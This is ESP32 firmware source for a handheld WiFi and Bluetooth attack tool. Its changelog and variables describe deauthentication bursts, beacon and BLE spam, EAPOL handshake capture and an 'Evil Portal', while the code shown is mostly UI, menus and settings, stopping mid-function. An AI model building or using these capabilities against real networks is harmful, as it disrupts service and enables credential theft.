/*
 * MARADER v2.0.4 — Radio reconnaissance tool
 *
 * Hardware: ESP32 WROOM32 + ST7735S 80x160 + EC11 encoder + CC1101 433MHz
 *
* v2.0.4: Раздел Settings (4-й раздел меню): локализация EN/RU (транслит — GLCD
  *     без кириллицы), Scan retries 1..5, Reset defaults — всё в NVS.
  *     Фикс «Scan FAILED при том, что сети есть»: kickWifiScan() = scanDelete +
  *     bleRelease (WiFi/BT делят одно радио) + ретраи на FAILED/таймаут
* v2.0.3: EAPOL активный (2 фазы: sniff станций -> deauth-бурст, фикс канала AP),
  *     Probe Sniff, Packet Monitor, Evil Portal (test-lab), партиции huge_app (3MB app)
  *     (корень бага EAPOL: esp_wifi_set_channel() в AP-режиме не применяется —
  *     канал задаётся в ap_config.ap.channel; DA рос, RX жил на канале 1)
 * v2.0.1: Реструктуризация меню + порт функций ESP32Marauder:
 *   - Главное меню: 3 раздела (WiFi / Bluetooth / Antenna)
 *   - Подменю разделов: карусель «иконка 48x48 + подпись» (SubItem/SubMenu)
 *   - EAPOL Sniffer: порт eapolSnifferCallback из ESP32Marauder (WiFiScan.cpp:
 *     10660) — ethertype 0x888e, Key Info биты → msg1..4, детект handshake;
 *     promiscuous на канале цели, счётчик Beacons
 *   - v2.0 (rev2): BLE мьютекс+снапшот+LRU, housekeeping, applyWifiStorageOnce,
 *     stopAP/bleRelease, аппаратный RNG пароля, genPassword, валидация AP,
 *     scan 120мс/канал + проверка запуска + OK=retry, clamp для длинных списков,
 *     fitText <hidden>, HINT_Y, snprintf вместо String, logErr, showTodo экран
 *
 * v2.0: Карусельная навигация, иконки 48x48 главное меню:
 *   - BLE: мьютекс + снапшот (рисуем копию, не живые данные), LRU-вытеснение
 *     вместо заморозки списка на 32 устройствах, housekeeping ушедших (30 с)
 *   - энкодер: дельта за loop, семь баз lastXStep удалены — дрейф невозможен
 *   - esp_wifi_set_storage(RAM) перенесён на момент после подъёма драйвера
 *   - stopAP(): смена режима не оставляет apRunning=true (фantom RUNNING)
 *   - BLE-стек освобождается (bleRelease) при выходе из BLE-меню (~30-50 КБ)
 *   - пароль: аппаратный esp_random без modulo bias, OK=save/BACK=cancel честно
 *   - scan: 120 мс/канал, проверка запуска, Timeout/Failed/Empty раздельно,
 *     OK=retry на пустых экранах, clamp вместо wrap в длинных списках
 *   - logErr(): кольцевой журнал ошибок; текст по пикселям (fitText), <hidden>
 *
 * v1.9.9: Критические исправления по коду:
 *   - WiFi scan OOB fix (apCount clamp to buffer size)
 *   - Deauth sniffer: BSSID filter + mutex for thread safety
 *   - BLE scan: mutex + snapshot for thread safety
 *   - BLE init: proper error handling (null-deref fix)
 *   - AP: stopAP() on exit (was running in background)
 *   - Beacon spam: STA→AP mode fix (was unpredictable)
 *   - Deauth broadcast: all stations per tick (was 1 station/tick)
 *   - millis() overflow safe: uint32_t differences everywhere
 *   - Button debounce: 30ms filter (was raw, false triggers)
 *   - Encoder: int64_t + detent delta (was truncated int)
 *   - String safety: strlcpy everywhere (was strncpy without termination)
 *   - UI geometry: unified constants (TOP=14, STEP=11, VISIBLE=5)
 *   - GATT Pair: setScanResponse(true) added (was missing, pairing failed)
 *   - beaconPower: quarter-dBm units, clamp to 80 (was 85*4 overflow)
 *   - sprintf → snprintf everywhere
 *   - Version: FW_VERSION macro (was hardcoded v1.3/v1.8 mismatch)
 *   - Dead code removed (subValues, unused vars)
 *
 * v1.8: Deauth-фича (скан → выбор точки → sniffing станций → directed deauth),
 *       beacon count: кратно 5, min 5, max 40 (5,10,15,20,25,30,35,40).
 *
 * v1.3: WiFi submenus with settings, real AP creation,
 *       beacon list (verified APIs: esp_wifi_80211_tx, esp_wifi_set_channel)
 *
 * VERIFIED API (core 2.0.17, esp_wifi.h):
 *   - esp_wifi_80211_tx(ifx, buf, len, en_sys_seq)  line 1021
 *   - esp_wifi_set_channel(primary, second)          line 615
 *   - esp_wifi_set_promiscuous / rx_cb / filter
 *
 * Encoder: quadrature -> attachFullQuad + getCount()/4
 * Display: TFT_eSPI + TFT_eSprite (NO U8g2)
 */

#include <TFT_eSPI.h>
#include <SPI.h>
#include <ESP32Encoder.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <NimBLEDevice.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include "icons.h"

#define FW_VERSION "2.0.4"

// === Локализация EN/RU ===
// Шрифт GLCD (font 1/2) НЕ содержит кириллицы — русские строки транслитом
// латиницей. Ограничение шрифт-набора TFT_eSPI, не кода.
int locLang = 0;            // 0=EN, 1=RU
int scanRetries = 3;        // ретраи WiFi-скана (Settings, NVS)
Preferences prefs;
const char* L(const char* en, const char* ru) { return locLang ? ru : en; }

// === Display ===
TFT_eSPI tft = TFT_eSPI();
TFT_eSprite spr = TFT_eSprite(&tft);

// === Encoder ===
#define ENC_CLK   32
#define ENC_DT    33
#define ENC_SW    25
ESP32Encoder encoder;
static int64_t encLastDetent = 0;   // база дельты: считаем ОДИН раз за loop

// === Button ===
// 30-мс антидребезг, long-press 400 мс (решение владельца 2026-12-15), клик
// по отпусканию (сравнение времени только через uint32_t-разности —
// безопасно при переполнении millis())
static bool btnStable = HIGH, btnLastRead = HIGH, btnLongFired = false;
static uint32_t btnLastChange = 0, btnDownAt = 0;
#define BTN_LONG_PRESS_MS 400
#define BTN_DEBOUNCE_MS 30

// === Журнал ошибок (кольцевой, 8 записей) + опциональный Serial-лог ===
#define DBG 0
#if DBG
  #define LOG(...) Serial.printf(__VA_ARGS__)
#else
  #define LOG(...)
#endif
struct ErrRec { uint32_t t; int16_t code; char what[16]; };
static ErrRec errLog[8];
static uint8_t errHead = 0;
void logErr(int16_t code, const char* what) {
  ErrRec& e = errLog[errHead];
  e.t = millis(); e.code = code;
  strlcpy(e.what, what, sizeof e.what);
  errHead = (errHead + 1) % 8;
  LOG("[ERR] %s -> %d\n", what, (int)code);
}
static void wifiCheck(esp_err_t e, const char* what) {
  if (e != ESP_OK) logErr((int16_t)e, what);
}

// === UI geometry (единая для всех списков) ===
static const int LIST_TOP = 14, LIST_STEP = 11, LIST_VISIBLE = 5;
static const int HINT_Y = 71;
static const int AP_CAP = 20;   // ёмкость буферов WiFi-скана

// === Main menu: 4 раздела (WiFi / Bluetooth / Antenna / Settings) ===
static const char* const MENU[] = {
  "WiFi",
  "Bluetooth",
  "Antenna",
  "Settings"
};
static const char* const MENU_RU[] = {
  "WiFi",
  "Bluetooth",
  "Antena",
  "Nastroyki"
};
static const int MENU_COUNT = (int)(sizeof(MENU) / sizeof(MENU[0]));
int menuIdx = 0;
int bleMenuIdx = 0;

// === Submenu-модель: список Пункт+Иконка, карусель «иконка 48x48 + текст» ===
struct SubItem { const char* label; const uint8_t* icon; };
struct SubMenu {
  const char* title;
  const SubItem* items;
  int count;
  int sel;
};
extern SubMenu SUB_MENUS[3];   // sel мутируется навигацией — не const
int curSubIdx = 0;

// EAPOL sniffer (порт концепции WIFI_SCAN_EAPOL из ESP32Marauder):
// считаем 4-way handshake-кадры на канале цели через promiscuous.
volatile int eapolCount = 0;
volatile uint8_t eapolMsgMask = 0;   // биты 0..3 = msgs 1..4
uint32_t eapolDeauthLast = 0;        // active EAPOL: период deauth-бурста
volatile int eapolDeauthCount = 0;   // active EAPOL: отправленные deauth-кадры
volatile int eapolBeacons = 0;
volatile uint32_t eapolLast = 0;
bool eapolScanMode = false;   // true: список точек выбран для EAPOL-мониторинга

// === Probe Sniff (порт WIFI_SCAN_PROBE, режим 1) ===
volatile int probeCount = 0;
volatile int probeBeacons = 0;
volatile uint32_t probeLast = 0;
struct ProbeRec { char ssid[33]; uint8_t mac[6]; int8_t rssi; uint32_t seen; };
#define PROBE_MAX 12
ProbeRec probeList[PROBE_MAX];
int probeUnique = 0;
bool probeScanMode = false;    // скан списка в режиме probe-снафа (не нужен — снаф идёт в эфир)

// === Packet Monitor (порт WIFI_PACKET_MONITOR, режим 7) ===
volatile uint32_t pmFrames = 0;
volatile uint32_t pmMgmt = 0, pmData = 0, pmCtrl = 0;
volatile uint32_t pmLast = 0;
volatile int8_t pmLastRssi = 0;
char pmLastSrc[20] = "";
bool pmHopMode = false;        // hopping по каналам

// === Evil Portal (порт WIFI_SCAN_EVIL_PORTAL, режим 30) ===
// Юридический контур: страница сообщает, что это тест; данные вводит сам
// пользователь. Никакой скрытой эксфильтрации.
bool epRunning = false;
int epHits = 0;
char epLog[160] = "";
WebServer* epServer = nullptr;
DNSServer* epDns = nullptr;
uint8_t eapolTargetBssid[6] = {0};
uint8_t eapolChannel = 0;
// === ACTIVE EAPOL: deauth-сессия (TX AP + RX promiscuous, snifferCb считает msgs) ===
bool eapolActiveDeauth = false;
bool eapolBroadcast = true;
int  eapolStationIdx = 0;

// === Screens ===
enum Screen { SCR_MENU,
              SCR_WIFI_SCAN, SCR_BEACON_MENU, SCR_BEACON_RUN,
              SCR_AP_MENU,   SCR_AP_RUN,
              SCR_DEAUTH_SCAN, SCR_DEAUTH_STATIONS, SCR_DEAUTH_RUN,
              SCR_BLE_MENU, SCR_BLE_SCAN, SCR_BLE_SPAM_MENU, SCR_BLE_SPAM_RUN,
              SCR_TODO, SCR_GENPASS, SCR_APINFO, SCR_SUB, SCR_EAPOL,
              SCR_EAPOL_STATIONS, SCR_PROBE_RUN,
              SCR_PM_MENU, SCR_PM_RUN, SCR_EP_MENU, SCR_EP_RUN, SCR_SETTINGS };
Screen curScreen = SCR_MENU;

// === Generic sub-level state ===
const char* const* subItems = nullptr;
int subCount = 0;
int subSel = 0;

// === Beacon settings ===
char beaconSSID[33] = "MARADER-GUEST";
#define BEACON_MIN   5
#define BEACON_MAX   40
int  beaconCount = 10;
int  beaconInterval = 5;      // задержка между beacon'ами (мс)
// TX power в quarter-dBm (шаг 0.25 dBm; максимум ESP32 = 80 = 20 dBm)
#define TX_POWER_MAX_QDBM 80
int  beaconPower = TX_POWER_MAX_QDBM;

// === Deauth state ===
#define DEAUTH_MAX_STATIONS 8
struct Station {
  uint8_t mac[6];
  bool valid;
};
Station deauthStations[DEAUTH_MAX_STATIONS];
int deauthStationCount = 0;
uint8_t deauthTargetBssid[6];
uint8_t deauthTargetChannel = 0;
bool deauthRunning = false;
uint32_t deauthLastPacket = 0;
uint32_t deauthStartTime = 0;
int deauthPacketCount = 0;
int deauthLastErr = 0;   // код последней ошибки TX (0 = OK)
bool snifferEnabled = false;
int deauthSelectedStation = 0;
int deauthStationScroll = 0;    // offset прокрутки списка станций
int deauthTargetNetIdx = 0;
#define DEAUTH_PERIOD_MS 50

// === AP settings ===
char apSSID[33] = "MARADER-AP";
char apPass[64] = "marader12345";   // WPA2, минимум 8 символов
char passCand[64] = {0};            // кандидат пароля из GenPass (OK=save/BACK=cancel)
// Канал AP не настраивается (правило: AP без указания канала) — WiFi выберет сам.
bool apRunning = false;

// Единая остановка AP: любая смена радио обязана вызывать её ДО WiFi.mode(),
// иначе apRunning остаётся true и showApIP() рисует фантомный RUNNING.
void stopAP() {
  if (!apRunning) return;
  WiFi.softAPdisconnect(true);
  apRunning = false;
}

// === BLE state ===
#define BLE_MAX_DEVICES 32
#define BLE_STALE_MS 30000   // ушедшее устройство: не видно дольше 30 с
struct MARADERBLEDevice {
  uint8_t mac[6];           // бинарный MAC
  uint8_t payload[64];      // advertising payload
  uint8_t payloadSize;
  int8_t rssi;
  uint32_t lastSeen;
  bool valid;
};
MARADERBLEDevice bleDevices[BLE_MAX_DEVICES];
volatile int bleDeviceCount = 0;
volatile bool bleScanActive = false;
volatile bool bleDirty = false;
int bleSelectedDevice = 0;
// Мьютекс: колбэк NimBLE пишет bleDevices[] из BLE-задачи, loop() читает.
// РИСОВАТЬ ПОД МЬЮТЕКСОМ НЕЛЬЗЯ (SPI push 4..8 мс заблокирует хост-задачу).
static SemaphoreHandle_t bleMux = nullptr;
// Снапшот: loop() копирует таблицу под мьютексом и рисует копию.
static MARADERBLEDevice bleSnap[BLE_MAX_DEVICES];
static int bleSnapCount = 0;
static bool bleDirtyRedraw = false;  // снапшот обновлён — нужен перерисов
static char bleLine[40];             // временный буфер строк BLE-экрана

// BLE Scan settings
int bleScanDuration = 10;    // секунд (5/10/30)

// BLE Spam settings
int bleSpamType = 0;         // 0=Apple, 1=Samsung, 2=Google, 3=Flipper, 4=BT Names, 5=All, 6=GATT Pair
int bleSpamInterval = 100;   // мс (50/100/200/500)
bool bleSpamRunning = false;
uint32_t bleSpamLastPacket = 0;
int bleSpamPacketCount = 0;
volatile int bleConnectCount = 0;
uint32_t bleLastConnect = 0;

// NimBLE объекты
NimBLEScan* pBLEScan = nullptr;
NimBLEServer* pBLEServer = nullptr;
NimBLEAdvertising* pBLEAdv = nullptr;
bool bleInitialized = false;

// === Random SSID generator: бытовой словарь ===
const char* SSID_PREFIX[] = {
  "HOME", "WiFi", "Network", "Internet", "Connect", "Link", "Net", "Access",
  "Guest", "Office", "Lab", "Studio", "Cafe", "Shop", "Hotel", "Apartment"
};
const char* SSID_SUFFIX[] = {
  "5G", "2.4G", "Main", "Backup", "Extended", "Primary", "Secondary",
  "Network", "Router", "AP", "Hotspot", "Point", "Station", "Hub"
};
const char* SSID_TECH[] = {
  "ASUS", "TP-Link", "D-Link", "Linksys", "Netgear", "ZTE", "Huawei",
  "Tenda", "Xiaomi", "Keenetic", "Edimax", "Belkin", "Buffalo"
};

String generateRandomSSID() {
  int type = random(3);
  String ssid;

  if (type == 0) {
    // PREFIX + SUFFIX
    ssid = String(SSID_PREFIX[random(16)]) + SSID_SUFFIX[random(14)];
  } else if (type == 1) {
    // TECH + number
    ssid = String(SSID_TECH[random(13)]) + "-" + String(random(100, 999));
  } else {
    // PREFIX + tech + number
    ssid = String(SSID_PREFIX[random(16)]) + SSID_TECH[random(13)] + String(random(10, 99));
  }

  return ssid;
}

// Аппаратный RNG (esp_random), без modulo bias, кламп по правилам WPA2 (8..63).
// Charset без неоднозначных 0/O/1/l/I — пароль можно диктовать голосом.
void genPassword(char* out, size_t cap, int len) {
  if (!cap) return;
  static const char cs[] =
    "abcdefghijkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789!@#$%^&*";
  const size_t n = sizeof(cs) - 1;
  if (len < 8)  len = 8;
  if (len > 63) len = 63;
  if ((size_t)len >= cap) len = (int)cap - 1;
  for (int i = 0; i < len; i++) {
    uint32_t lim = UINT32_MAX - (UINT32_MAX % n), r;   // порог без bias
    do { r = esp_random(); } while (r >= lim);
    out[i] = cs[r % n];
  }
  out[len] = '\0';
}

int wifiSelected = 0;
// === WiFi scan state ===
char apSSIDBuf[AP_CAP][33];
int  apRSSI[AP_CAP];
int  apChannel[AP_CAP];      // каналы найденных сетей (для deauth)
int  apCount = 0;
bool scanInProgress = false;
uint32_t scanStart = 0;
bool deauthScanMode = false;   // true если скан запущен из меню Deauth
bool scanEmpty = false;        // пустой/ошибочный экран: OK = повторить скан
int scanAttempt = 0;           // активная попытка скана (ретраи при FAILED)

// Единый запуск асинхронного WiFi-скана с чисткой предыдущего handle.
// ПРОВЕРЕНО: WiFi.scanNetworks() возвращает WIFI_SCAN_FAILED, если прошлый
// async-скан не удалён (scanDelete) или радиоканал занят BLE-стеком
// (коEXISTENCE ESP32: один радиомодуль на WiFi+BT). Отсюда «Scan FAILED
// при том, что сети есть». Чистим handle и освобождаем BLE перед стартом.
static bool kickWifiScan() {
  WiFi.scanDelete();
  if (bleInitialized) bleRelease();   // освобождаем радио (NimBLE ~30-50 КБ + коEXISTENCE)
  applyWifiStorageOnce();
  int16_t r = WiFi.scanNetworks(/*async=*/true, /*hidden=*/true,
                                /*passive=*/false, /*max_ms_per_chan=*/120);
  return r != WIFI_SCAN_FAILED;
}

// esp_wifi_set_storage требует ИНИЦИАЛИЗИРОВАННОГО драйвера: вызов в setup()
// до первого WiFi.mode() возвращал ESP_ERR_WIFI_NOT_INIT — «фикс износа NVS»
// молча не работал. Применяем после поднятия радио и проверяем код возврата.
static void applyWifiStorageOnce() {
  static bool applied = false;
  if (applied) return;
  esp_err_t e = esp_wifi_set_storage(WIFI_STORAGE_RAM);
  if (e == ESP_OK) applied = true;
  else wifiCheck(e, "set_storage");
}

// ============================ SETUP ============================
void setup() {
  delay(500);
  // Настройки из NVS (Settings-раздел): язык и ретраи скана
  prefs.begin("marader", false);
  locLang = prefs.getInt("lang", 0);
  scanRetries = constrain(prefs.getInt("retries", 3), 1, 5);
  tft.init();
  tft.setRotation(3);
  tft.fillScreen(TFT_BLACK);
  spr.setColorDepth(16);  // 16 bpp = RGB565, чище цвет
  if (!spr.createSprite(160, 80)) {
    tft.drawString("Sprite OOM", 4, 30, 2);
    while (true) delay(1000);
  }

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("MARADER", 40, 25, 2);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(FW_VERSION, 50, 45, 2);
  spr.pushSprite(0, 0);
  delay(800);

  // Мьютекс таблицы BLE-устройств (колбэк NimBLE vs loop)
  bleMux = xSemaphoreCreateMutex();
  if (!bleMux) {
    tft.drawString("Mux OOM", 4, 30, 2);
    while (true) delay(1000);
  }

  // Random seed: один раз на всю прошивку (hardware RNG)
  randomSeed(esp_random());

  pinMode(ENC_SW, INPUT_PULLUP);
  ESP32Encoder::useInternalWeakPullResistors = puType::up;
  encoder.attachFullQuad(ENC_CLK, ENC_DT);
  encoder.setCount(0);
  encoder.setFilter(1023);  // аппаратный фильтр дребезга (~12.8 мкс)
  encLastDetent = encoder.getCount() / 4;

  WiFi.mode(WIFI_OFF);
  drawMenu();
}

// ============================ LOOP ============================
void loop() {
  // --- Encoder: дельта детентов, считаем ОДИН раз за loop ---
  // Обработчики получают дельту аргументом; абсолютных баз больше нет —
  // дрейф выбора при смене экрана невозможен по построению.
  int64_t detent = encoder.getCount() / 4;
  int d = (int)(detent - encLastDetent);
  encLastDetent = detent;

  // --- Button: антидребезг BTN_DEBOUNCE_MS, long-press BTN_LONG_PRESS_MS ---
  bool raw = digitalRead(ENC_SW);
  uint32_t now = millis();
  if (raw != btnLastRead) { btnLastRead = raw; btnLastChange = now; }
  if ((uint32_t)(now - btnLastChange) >= BTN_DEBOUNCE_MS) {
    if (raw != btnStable) {
      btnStable = raw;
      if (btnStable == LOW) { btnDownAt = now; btnLongFired = false; }
      else if (!btnLongFired) onSelect();  // клик по отпусканию
    }
    if (btnStable == LOW && !btnLongFired && (uint32_t)(now - btnDownAt) >= BTN_LONG_PRESS_MS) {
      btnLongFired = true;
      onBack();
    }
  }

  // --- BLE housekeeping: уплотняем ушедшие устройства (раз в секунду) ---
  bleHousekeeping();

  // --- Dispatch ---
  switch (curScreen) {
    case SCR_MENU:        handleMenuNav(d); break;
    case SCR_SUB:         handleSectionNav(d); break;
    case SCR_WIFI_SCAN:
    case SCR_DEAUTH_SCAN:
      if (scanInProgress) handleWifiScan();
      else handleWifiNav(d);  // навигация по результатам
      break;
    case SCR_DEAUTH_STATIONS:
      handleStationNav(d);
      tickStationScreen();   // автообновление при появлении станций
      break;
    case SCR_BEACON_MENU:
    case SCR_AP_MENU:     handleSubNav(d); break;
    case SCR_BEACON_RUN:
    case SCR_AP_RUN:
    case SCR_TODO:
    case SCR_GENPASS:
    case SCR_APINFO:    break;
    case SCR_DEAUTH_RUN:  tickDeauth(); break;
    case SCR_BLE_MENU:    handleBLEMenuNav(d); break;
    case SCR_BLE_SCAN:    bleTick(d); break;
    case SCR_BLE_SPAM_MENU: handleBLESpamMenuNav(d); break;
    case SCR_BLE_SPAM_RUN:  tickBLESpam(); break;
    case SCR_EAPOL:       tickEapol(); break;
    case SCR_EAPOL_STATIONS:
      handleStationNav(d);
      tickStationScreen();
      break;
    case SCR_PROBE_RUN:   tickProbe(); break;
    case SCR_PM_MENU:     handleSubNav(d); break;
    case SCR_PM_RUN:      tickPacketMonitor(d); break;
    case SCR_EP_MENU:     handleSubNav(d); break;
    case SCR_EP_RUN:      epTick(); break;
    case SCR_SETTINGS:    handleSettingsNav(d); break;
  }

  vTaskDelay(1);  // отдать CPU idle-задаче (страховка от task WDT)
}

// ============================ GENERIC LIST UI ====================
// Рисует список строк с прокруткой. rowsTotal — всего строк (включая заголовок).
// Выделяемый индекс — hl (или -1 если нет выделения).
void drawList(const char* title, const char* const* items, int count, int hl,
              const char* hint, int scrollOffset) {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(title, 2, 2, 1);

  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scrollOffset + i;
    if (idx >= count) break;
    int y = LIST_TOP + i * LIST_STEP;
    if (idx == hl) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    spr.drawString(items[idx], 4, y, 1);
  }

  // Индикатор прокрутки
  if (count > LIST_VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", (hl >= 0 ? hl + 1 : 0), count);
    spr.drawString(info, 128, 2, 1);
  }

  if (hint) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString(hint, 4, HINT_Y, 1);
  }
  spr.pushSprite(0, 0);
}

// Вычисляет offset прокрутки так, чтобы hl всегда был виден
int calcScroll(int hl, int count, int visible) {
  if (count <= visible) return 0;
  int off = hl - visible / 2;
  if (off < 0) off = 0;
  if (off > count - visible) off = count - visible;
  return off;
}

// === Карусельная навигация (wrap-around) ===
// Возвращает idx в диапазоне [0, count-1] с зацикливанием.
// Применять в КОРОТКИХ меню; для длинных списков — clampIdx (телепорт окна
// прокрутки при перескоке с последней записи на первую неудобен).
int carouselIdx(int idx, int count, int delta) {
  if (count <= 0) return 0;
  int raw = idx + delta;
  int wrapped = raw % count;
  if (wrapped < 0) wrapped += count;
  return wrapped;
}

// Кламп для длинных списков: без wrap-around
int clampIdx(int idx, int count, int delta) {
  if (count <= 0) return 0;
  int raw = idx + delta;
  if (raw < 0) raw = 0;
  if (raw > count - 1) raw = count - 1;
  return raw;
}

// Обрезка строки по ШИРИНЕ в пикселях (не по символам) с признаком «..»
void fitText(char* s, size_t cap, int maxW, uint8_t font = 1) {
  if (spr.textWidth(s, font) <= maxW) return;
  size_t n = strlen(s);
  while (n > 1 && spr.textWidth(s, font) > maxW - 6) s[--n] = '\0';
  strlcat(s, "..", cap);
}

// ============================ MAIN MENU ============================
// Иконки 48x48: разделы главного меню
static const uint8_t* const MENU_ICONS[] = {
  icon_wifi, icon_bluetooth, icon_rf, icon_settings
};

// === Подменю разделов (пункт + иконка 48x48) ===
static const SubItem WIFI_ITEMS[] = {
  {"WiFi Scan",     icon_scan},
  {"Beacon Spam",   icon_beacon},
  {"Deauth",        icon_deauth},
  {"Create AP",     icon_ap},
  {"EAPOL Sniff",   icon_info},
  {"Probe Sniff",   icon_scan},
  {"Pkt Monitor",   icon_rf},
  {"Evil Portal",   icon_ap}
};
static const SubItem BT_ITEMS[] = {
  {"BLE Scan",      icon_ble_scan},
  {"BLE Spam",      icon_ble_spam}
};
static const SubItem RF_ITEMS[] = {
  {"RF Spectrum",   icon_rf},
  {"RF Play Freq",  icon_rf},
  {"RF Record",     icon_rf}
};
SubMenu SUB_MENUS[3] = {
  {"WiFi",      WIFI_ITEMS, 8, 0},
  {"Bluetooth", BT_ITEMS,   2, 0},
  {"Antenna",   RF_ITEMS,   3, 0}
};

void drawMenu() {
  spr.fillSprite(TFT_BLACK);

  // Иконка по центру: x=(160-48)/2=56, y=8
  const int iconX = (160 - 48) / 2;
  const int iconY = 8;
  spr.drawBitmap(iconX, iconY, MENU_ICONS[menuIdx], 48, 48, TFT_WHITE);

  // Подпись снизу: по центру; шрифт 2 только если влезает в 156px
  // (иначе (160-labelW)/2 уходит в минус и текст режется слева)
  const char* label = locLang ? MENU_RU[menuIdx] : MENU[menuIdx];
  int font = (spr.textWidth(label, 2) <= 156) ? 2 : 1;
  int labelW = spr.textWidth(label, font);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(label, (160 - labelW) / 2, (font == 2) ? 62 : 66, font);

  // Индикатор прокрутки: N/total
  char info[12];
  snprintf(info, sizeof info, "%d/%d", menuIdx + 1, MENU_COUNT);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(info, 128, 2, 1);

  spr.pushSprite(0, 0);
}

// === Навигация: дельта приходит аргументом из loop() ===
// Абсолютных баз (lastMenuStep/.../resetEncoderState) больше нет: при входе
// на экран через OK синхронизировать нечего — дрейф исключён по построению.

void handleMenuNav(int d) {
  if (!d) return;
  menuIdx = carouselIdx(menuIdx, MENU_COUNT, d);
  drawMenu();
}

// BLE menu navigation
void handleBLEMenuNav(int d) {
  if (!d) return;
  bleMenuIdx = carouselIdx(bleMenuIdx, 2, d);

  static const char* bleItems[] = {"BLE Scan", "BLE Spam"};
  static const char* hint = "OK=sel  BACK";
  drawList("BLE", bleItems, 2, bleMenuIdx, hint, calcScroll(bleMenuIdx, 2, LIST_VISIBLE));
}

// BLE Spam type menu navigation
void handleBLESpamMenuNav(int d) {
  if (!d) return;
  bleSpamType = carouselIdx(bleSpamType, 7, d);

  static const char* spamItems[] = {"Apple", "Samsung", "Google", "Flipper", "BT Names", "All", "GATT Pair"};
  static const char* hint = "OK=start  BACK";
  drawList("BLE Spam Type", spamItems, 7, bleSpamType, hint, calcScroll(bleSpamType, 7, LIST_VISIBLE));
}

// ============================ SETTINGS ============================
// Раздел «Settings»: язык EN/RU и ретраи WiFi-скана. Значения живут в NVS
// (namespace "marader") — выживают между перезагрузками. Смена языка
// применяется мгновенно (все экраны перерисовываются).
const char* SETTINGS_ITEMS[] = {"Language:", "Scan retries:", "Reset defaults"};
int settingsSel = 0;

const char* settingsValue(int idx) {
  static char buf[24];
  if (idx == 0) snprintf(buf, sizeof buf, "%s", locLang ? "RU" : "EN");
  else if (idx == 1) snprintf(buf, sizeof buf, "%d", scanRetries);
  else snprintf(buf, sizeof buf, "-> defaults");
  return buf;
}

void openSettings() {
  curScreen = SCR_SETTINGS;
  curSubIdx = 3;
  settingsSel = 0;
  drawSettings();
}

void drawSettings() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(L("Settings", "Nastroyki"), 2, 2, 1);
  for (int i = 0; i < 3; i++) {
    int y = LIST_TOP + i * LIST_STEP;
    if (i == settingsSel) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    char buf[40];
    const char* lab = (i == 0) ? L("Language", "Yazyk")
                  : (i == 1) ? L("Scan retries", "Povtory skana")
                             : L("Reset defaults", "Sbrosov");
    snprintf(buf, sizeof buf, "%s %s", lab, settingsValue(i));
    spr.drawString(buf, 4, y, 1);
  }
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(L("OK=change  BACK", "OK=menyat  BACK"), 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void handleSettingsNav(int d) {
  if (!d) return;
  settingsSel = carouselIdx(settingsSel, 3, d);
  drawSettings();
}

void settingsOk() {
  if (settingsSel == 0) {
    locLang = !locLang;
    prefs.putInt("lang", locLang);
  } else if (settingsSel == 1) {
    scanRetries = scanRetries % 5 + 1;   // 1..5
    prefs.putInt("retries", scanRetries);
  } else {
    locLang = 0;
    scanRetries = 3;
    prefs.putInt("lang", locLang);
    prefs.putInt("retries", scanRetries);
  }
  drawSettings();
}

// Перевод подписей разделов (шрифт GLCD без кириллицы — транслит).
const char* trLabel(const char* s) {
  static const struct { const char* en; const char* ru; } T[] = {
    {"WiFi Scan", "Skan WiFi"}, {"Beacon Spam", "Spam Beacon"},
    {"Deauth", "Deauth"}, {"Create AP", "Sozdat AP"},
    {"EAPOL Sniff", "EAPOL Snif"}, {"Probe Sniff", "Probe Snif"},
    {"Pkt Monitor", "Monitor Pktov"}, {"Evil Portal", "Zahvat Portal"},
    {"BLE Scan", "BLE Skan"}, {"BLE Spam", "BLE Spam"},
    {"RF Spectrum", "RF Spektr"}, {"RF Play Freq", "RF Gener"},
    {"RF Record", "RF Zapisi"},
    {nullptr, nullptr}
  };
  if (!locLang) return s;
  for (int i = 0; T[i].en; i++)
    if (strcmp(s, T[i].en) == 0) return T[i].ru;
  return s;
}

// ============================ SELECT / BACK ============================
// Открыть подменю раздела i (карусель «иконка 48x48 + подпись»)
void openSection(int i) {
  if (i < 0 || i >= MENU_COUNT) return;
  if (i == 3) { openSettings(); return; }  // Settings — собственный экран, не SubMenu
  curSubIdx = i;
  curScreen = SCR_SUB;
  drawSection();
}

void drawSection() {
  const SubMenu& sm = SUB_MENUS[curSubIdx];
  spr.fillSprite(TFT_BLACK);

  const SubItem& it = sm.items[sm.sel];
  const int iconX = (160 - 48) / 2;
  spr.drawBitmap(iconX, 8, it.icon, 48, 48, TFT_WHITE);

  const char* label = trLabel(it.label);
  int font = (spr.textWidth(label, 2) <= 156) ? 2 : 1;
  int labelW = spr.textWidth(label, font);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(label, (160 - labelW) / 2, (font == 2) ? 62 : 66, font);

  char info[12];
  snprintf(info, sizeof info, "%d/%d", sm.sel + 1, sm.count);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString(info, 128, 2, 1);

  spr.pushSprite(0, 0);
}

void handleSectionNav(int d) {
  if (!d) return;
